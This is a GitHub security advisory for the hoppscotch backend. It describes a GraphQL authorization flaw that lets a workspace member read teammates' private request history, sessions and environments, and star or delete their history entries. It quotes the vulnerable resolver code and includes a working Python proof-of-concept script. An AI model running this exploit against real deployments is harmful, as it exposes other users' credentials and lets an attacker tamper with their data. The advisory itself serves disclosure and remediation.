fetched 2026-12-09 01:05  by the knowledge lane from https://github.com/hoppscotch/hoppscotch/security/advisories/GHSA-p25p-g9jp-7q46

Cross-user private data exposure and UserHistory IDOR via team GraphQL resolvers · Advisory · hoppscotch/hoppscotch · GitHub — github.com (2026-07-06)
https://github.com/hoppscotch/hoppscotch/security/advisories/GHSA-p25p-g9jp-7q46

Cross-user private data exposure and UserHistory IDOR via team GraphQL resolvers · Advisory · hoppscotch/hoppscotch · GitHub

# Cross-user private data exposure and UserHistory IDOR via team GraphQL resolvers 

 High 

jamesgeorge007 published GHSA-p25p-g9jp-7q46

Jul 6, 2026

 hoppscotch-backend (Self-Hosted) (Docker Image) 

## Affected versions

<= 2026.5.0

## Patched versions

2026.6.0

## Summary

The primary issue is an IDOR/BOLA that allows an authenticated workspace member to modify or delete another member's private `UserHistory` entries through the backend GraphQL `toggleHistoryStarStatus` and `removeRequestFromHistory` flows. This becomes practically exploitable because the team GraphQL path `team`, `teamMembers.user`, `RESTHistory`, and `GQLHistory` overexposes another user's private history and session data, allowing the attacker to easily obtain the required history IDs. As a result, a low-privileged but legitimate user can read another user's request history, session data, request contents, and authorization headers, and then tamper with or delete that user's private history entries.

## Description

Hoppscotch supports collaboration through shared workspaces, but its data model clearly separates shared workspace resources from private user-owned resources. `TeamCollection`, `TeamRequest`, and `TeamEnvironment` are shared resources, while `UserHistory`, `currentRESTSession`, and `currentGQLSession` are private per-user resources. Because of that distinction, membership in the same workspace should not grant access to another user's private history or active session state.

The core vulnerability is that `toggleHistoryStarStatus` and `removeRequestFromHistory` treat another user's private `UserHistory` object as if it belonged to the current requester. The practical exploit path exists because the backend GraphQL API returns teammate `User` objects and then resolves private `RESTHistory`, `GQLHistory`, `currentRESTSession`, and `currentGQLSession` fields for those users. The default UI does not request these fields, but that does not provide security. The server exposes them at the GraphQL schema level, so any authenticated low-privileged workspace member can use browser developer tools, an arbitrary GraphQL client, or a simple script to query them directly and retrieve another member's private request history and current session data.

Once the attacker receives another user's history IDs in that GraphQL response, they can invoke `toggleHistoryStarStatus` or `removeRequestFromHistory` against those objects. Those mutations only enforce authentication and do not verify that the targeted history entry is actually owned by the current requester. In other words, the core of this report is an IDOR that lets one user modify or delete another user's private `UserHistory`, while the team GraphQL overexposure makes the required object IDs realistically obtainable. This crosses the boundary of normal collaboration features and becomes a direct access control failure against private user data.

## Expected Behavior

When a workspace member queries team information, teammate `User` objects should expose only the minimum profile fields required for collaboration. Another user's private `RESTHistory`, `GQLHistory`, `currentRESTSession`, and `currentGQLSession` should only be accessible when the requester is the owner of that data or is explicitly authorized with a privileged administrative role.

Likewise, APIs that modify private history entries, such as `toggleHistoryStarStatus` and `removeRequestFromHistory`, must not trust a submitted history ID alone. They should verify that the currently authenticated user is the owner of the referenced object before allowing any read, update, or delete action. If ownership cannot be established, the request should be rejected.

## Root Cause

The data model shows that `UserHistory` is a private user-owned resource. It is linked only to `userUid` and has no `teamID`, which means it is not designed as a shared team resource.

File: `packages/hoppscotch-backend/prisma/schema.prisma`

```
model UserHistory {
  id               String   @id @default(cuid())
  userUid          String
  reqType          ReqType
  request          Json
  responseMetadata Json
  isStarred        Boolean
  executedOn       DateTime @default(now()) @db.Timestamptz(3)
  user             User     @relation(fields: [userUid], references: [uid], onDelete: Cascade)
}
```

However, team details are available to any authenticated team member with `VIEWER` or above. That by itself may be legitimate, but the problem starts with what is subsequently exposed through the returned `User` object.

File: `packages/hoppscotch-backend/src/team/team.resolver.ts`

```
@Query(() => Team, {
  description: 'Returns the detail of the team with the given ID',
  nullable: true,
})
@UseGuards(GqlAuthGuard, GqlTeamMemberGuard)
@RequiresTeamRole(
  TeamAccessRole.VIEWER,
  TeamAccessRole.EDITOR,
  TeamAccessRole.OWNER,
)
team(teamID: string): Promise<Team | null> {
  return this.teamService.getTeamWithID(teamID);
}
```

When a team member is resolved, the full teammate `User` object is returned, including stringified active session data. At that point, the requester already gains access to another user's private session information.

File: `packages/hoppscotch-backend/src/team/team-member.resolver.ts`

```
@ResolveField(() => User)
async user(@Parent() teamMember: TeamMember): Promise<User> {
  const member = await this.userService.findUserById(teamMember.userUid);
  if (O.isNone(member)) throwErr(USER_NOT_FOUND);

  return {
    ...member.value,
    currentRESTSession: JSON.stringify(member.value.currentRESTSession),
    currentGQLSession: JSON.stringify(member.value.currentGQLSession),
  };
}
```

The returned `User` object also has private history resolvers attached to it. Those resolvers do not check who the requester is. They simply use the parent `User`'s `uid` and return that user's private history.

File: `packages/hoppscotch-backend/src/user-history/user.resolver.ts`

```
@ResolveField(() => [UserHistory], {
  description: 'Returns a users REST history',
})
async RESTHistory(
  @Parent() user: User,
  @Args() args: PaginationArgs,
): Promise<UserHistory[]> {
  return await this.userHistoryService.fetchUserHistory(
    user.uid,
    args.take,
    ReqType.REST,
  );
}

@ResolveField(() => [UserHistory], {
  description: 'Returns a users GraphQL history',
})
async GQLHistory(
  @Parent() user: User,
  @Args() args: PaginationArgs,
): Promise<UserHistory[]> {
  return await this.userHistoryService.fetchUserHistory(
    user.uid,
    args.take,
    ReqType.GQL,
  );
}
```

Finally, the history mutations accept a `uid` argument but do not use it to authorize the operation. They update or delete rows using only `id`, so any attacker who knows another user's history ID can modify that object without an ownership check.

File: `packages/hoppscotch-backend/src/user-history/user-history.service.ts`

```
async toggleHistoryStarStatus(uid: string, id: string) {
  const userHistory = await this.fetchUserHistoryByID(id);
  if (O.isNone(userHistory)) {
    return E.left(USER_HISTORY_NOT_FOUND);
  }

  const updatedHistory = await this.prisma.userHistory.update({
    where: {
      id: id,
    },
    data: {
      isStarred: !userHistory.value.isStarred,
    },
  });
}

async removeRequestFromHistory(uid: string, id: string) {
  const delUserHistory = await this.prisma.userHistory.delete({
    where: {
      id: id,
    },
  });
}
```

The defect is therefore the combination of two implementation issues. First, team-scoped GraphQL exposure leaks another user's private `UserHistory` and active session data. Second, the private history mutations trust object IDs without enforcing ownership. Together, those flaws create a realistic attack chain that leads from information disclosure to unauthorized modification or deletion of another user's private data.

## PoC

The following PoC uses only the `requests` module and follows the real application flow. It logs in as a low-privileged workspace member, directly sends a GraphQL `team` query to the backend instead of relying on the default UI, extracts another member's private `RESTHistory` and `GQLHistory` entries as well as `currentRESTSession`, and then uses the exposed history ID to toggle the victim's history state before restoring it.

Prerequisites:

- The attacker and victim are members of the same workspace.
- The victim has at least one history entry.
- The attacker only needs a normal authenticated account. No administrative privileges are required.

```
import json
import requests

BASE_URL = "http://localhost:3170"

# Replace with values for a normal authenticated low-privileged member
MAGIC_TOKEN = "demo-attacker-check"
DEVICE_IDENTIFIER = "demo-device-attacker"

# Shared workspace and victim identifiers
TEAM_ID = "team_demo_red"
VICTIM_EMAIL = "victim@demo.local"

TEAM_QUERY = """
query DemoTeam($teamID: ID!, $take: Int!) {
  team(teamID: $teamID) {
    id
    name
    teamMembers {
      role
      user {
        uid
        email
        currentRESTSession
        currentGQLSession
        RESTHistory(take: $take) {
          id
          userUid
          reqType
          isStarred
          request
          responseMetadata
          executedOn
        }
        GQLHistory(take: $take) {
          id
          userUid
          reqType
          isStarred
          request
          responseMetadata
          executedOn
        }
      }
    }
  }
}
"""

TOGGLE_QUERY = """
mutation ToggleHistory($id: ID!) {
  toggleHistoryStarStatus(id: $id) {
    id
    userUid
    isStarred
  }
}
"""

session = requests.Session()

# 1. Log in as the attacker
verify_resp = session.post(
    f"{BASE_URL}/v1/auth/verify",
    json={
        "token": MAGIC_TOKEN,
        "deviceIdentifier": DEVICE_IDENTIFIER,
    },
    timeout=15,
)
verify_resp.raise_for_status()

assert "access_token" in session.cookies, "login failed"
assert "refresh_token" in session.cookies, "login failed"

# 2. Query the shared workspace directly through GraphQL
team_resp = session.post(
    f"{BASE_URL}/graphql",
    json={
        "query": TEAM_QUERY,
        "variables": {
            "teamID": TEAM_ID,
            "take": 5,
        },
    },
    timeout=15,
)
team_resp.raise_for_status()
team_data = team_resp.json()["data"]["team"]

victim = None
for member in team_data["teamMembers"]:
    user = member["user"]
    print(
        f"role={member['role']} email={user['email']} "
        f"rest={len(user['RESTHistory'])} gql={len(user['GQLHistory'])}"
    )
    if user["email"] == VICTIM_EMAIL:
        victim = user

assert victim is not None, "victim not found"

print("\n[+] victim currentRESTSession excerpt")
print(victim["currentRESTSession"][:200])

print("\n[+] victim REST history exposed to attacker")
for entry in victim["RESTHistory"]:
    print(entry["id"], entry["userUid"], entry["isStarred"])

target_history_id = victim["RESTHistory"][0]["id"]
original_star_state = victim["RESTHistory"][0]["isStarred"]

# 3. Modify the victim's private history as the attacker
toggle_resp = session.post(
    f"{BASE_URL}/graphql",
    json={
        "query": TOGGLE_QUERY,
        "variables": {
            "id": target_history_id,
        },
    },
    timeout=15,
)
toggle_resp.raise_for_status()
toggle_data = toggle_resp.json()["data"]["toggleHistoryStarStatus"]

print("\n[+] star state modification result")
print(json.dumps(toggle_data, indent=2))

# 4. Restore the original state
restore_resp = session.post(
    f"{BASE_URL}/graphql",
    json={
        "query": TOGGLE_QUERY,
        "variables": {
            "id": target_history_id,
        },
    },
    timeout=15,
)
restore_resp.raise_for_status()
restore_data = restore_resp.json()["data"]["toggleHistoryStarStatus"]

assert restore_data["isStarred"] == original_star_state
print("\n[+] restoration complete")
print(json.dumps(restore_data, indent=2))
```

This PoC demonstrates the following observable effects:

- The attacker can read the victim's `currentRESTSession`, `RESTHistory`, and `GQLHistory` using only a normal authenticated workspace session.
- The GraphQL response directly includes the victim's history IDs and `userUid`.
- Calling `toggleHistoryStarStatus(id: victim_history_id)` returns the victim's `userUid` and changes the victim's private history entry.
- The restore step succeeds, confirming that this is not just an information disclosure issue but also a real unauthorized write primitive against another user's private history.

## Impact

The attacker is a remote normal user and does not need server access or administrative privileges. The only preconditions are that the attacker is a member of the same shared workspace and that the victim has personal history entries. Those are realistic conditions in normal collaborative use. The history feature is an official product feature and is enabled by default, so this issue does not depend on an artificial lab-only configuration or shell-level manipulation of the server.

A realistic abuse scenario is that a contractor, guest, or low-privileged viewer in a shared workspace uses GraphQL directly to enumerate another teammate's private request history. Those entries can contain internal API paths, parameters, authorization headers, API keys, request bodies, and response metadata. After identifying a target entry, the attacker can toggle or delete it to tamper with that user's private activity record or remove evidence of sensitive requests.

In practice, this impacts confidentiality, integrity, and availability. Confidentiality is affected because another user's private request history and active session data can be read. Integrity is affected because the attacker can modify another user's history entries. Availability is affected because the attacker can delete those entries, removing the victim's private working history and reducing traceability.

## Patch Recommendation

The `User` object returned in a team context should be reduced to the minimum collaboration-safe profile fields. Private user-only data such as `RESTHistory`, `GQLHistory`, `currentRESTSession`, and `currentGQLSession` should not be resolved in a shared workspace context unless a strict and explicit authorization rule allows it.

In addition, `toggleHistoryStarStatus`, `removeRequestFromHistory`, and any similar personal-history operations must stop acting on object IDs alone. All data access paths for private history should include ownership enforcement based on the currently authenticated user so that only the real owner can read, modify, or delete that history. If product intent requires workspace-shared history, that should be implemented as a separate team-owned resource with an explicit authorization model instead of reusing private `UserHistory`.

## Additional affected private `User` fields

The same team-context over-exposure is not limited to history and session state. When a teammate `User` object is resolved, three more private per-user fields resolve off the parent `User`'s `uid` with no ownership check, so any authenticated workspace member can read them for another user:

- `User.environments` — the user's personal environments, including variable values
- `User.globalEnvironments` — the user's global environment
- `User.settings` — the user's settings

In practice a team `VIEWER` can read another member's personal and global environment variables and their settings alongside the history and session data already described above.

These reads are fixed in the same change (#6409, released in `2026.6.0`): the field resolvers now run under `GqlAuthGuard` and explicitly check that the requester owns the parent `User` — a non-owner receives an empty list for `environments`, an error for `globalEnvironments`, and `USER_SETTINGS_NOT_FOUND` for `settings`. The `UserHistory` tampering is closed separately, in the service layer, by scoping the star and delete queries to the requester's `userUid`, and `currentRESTSession` / `currentGQLSession` are no longer returned on cross-user `User` objects.

This advisory is the canonical record for the issue; overlapping reports describing the same resolver-level exposure and the `UserHistory` IDOR are consolidated here, with all reporters credited.

### Severity

 High 

 This score calculates overall vulnerability severity from 0 to 10 and is based on the Common Vulnerability Scoring System (CVSS). 

#### CVSS v3 base metrics

 Attack vector 

Network

 Attack complexity 

Low

 Privileges required 

 User interaction 

None

 Scope 

Unchanged

 Confidentiality 

High

 Integrity 

 Attack vector: More severe the more the remote (logically and physically) an attacker can be in order to exploit the vulnerability. 

 Attack complexity: More severe for the least complex attacks. 

 Privileges required: More severe if no privileges are required. 

 User interaction: More severe when no user interaction is required. 

 Scope: More severe when a scope change occurs, e.g. one vulnerable component impacts resources in components beyond its security scope. 

 Confidentiality: More severe when loss of data confidentiality is highest, measuring the level of data access available to an unauthorized user. 

 Integrity: More severe when loss of data integrity is the highest, measuring the consequence of data modification possible by an unauthorized user. 

 Availability: More severe when the loss of impacted component availability is highest. 

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:L

### Weaknesses

 Weakness CWE-200 

#### Exposure of Sensitive Information to an Unauthorized Actor

 The product exposes sensitive information to an actor that is not explicitly authorized to have access to that information. Learn more on MITRE.

 Weakness CWE-639 

#### Authorization Bypass Through User-Controlled Key

 The system's authorization functionality does not prevent one user from gaining access to another user's data or record by modifying the key value identifying the data. Learn more on MITRE.

 Weakness CWE-862 

#### Missing Authorization

 The product does not perform an authorization check when an actor attempts to access a resource or perform an action. Learn more on MITRE.

### Credits

- ![@34selen](https://avatars.githubusercontent.com/u/73600142?s=40&v=4) 34selen Reporter 
- ![@zerlyer](https://avatars.githubusercontent.com/u/94057918?s=40&v=4) zerlyer Reporter 
- ![@agent-killjoy](https://avatars.githubusercontent.com/u/79434893?s=40&v=4) agent-killjoy Reporter 
- ![@alexwaira](https://avatars.githubusercontent.com/u/270845616?s=40&v=4) alexwaira Reporter 
- ![@aisafe-bot](https://avatars.githubusercontent.com/u/253543362?s=40&v=4) aisafe-bot Finder 
- ![@dnlid](https://avatars.githubusercontent.com/u/31289147?s=40&v=4) dnlid Reporter 
- ![@AntarikshaAkhileshSharma](https://avatars.githubusercontent.com/u/64725395?s=40&v=4) AntarikshaAkhileshSharma Reporter 
- ![@oksuzkayra](https://avatars.githubusercontent.com/u/74203632?s=40&v=4) oksuzkayra Reporter 
- ![@iamharshitgupta](https://avatars.githubusercontent.com/u/31447083?s=40&v=4) iamharshitgupta Reporter 

© 2026 GitHub, Inc.
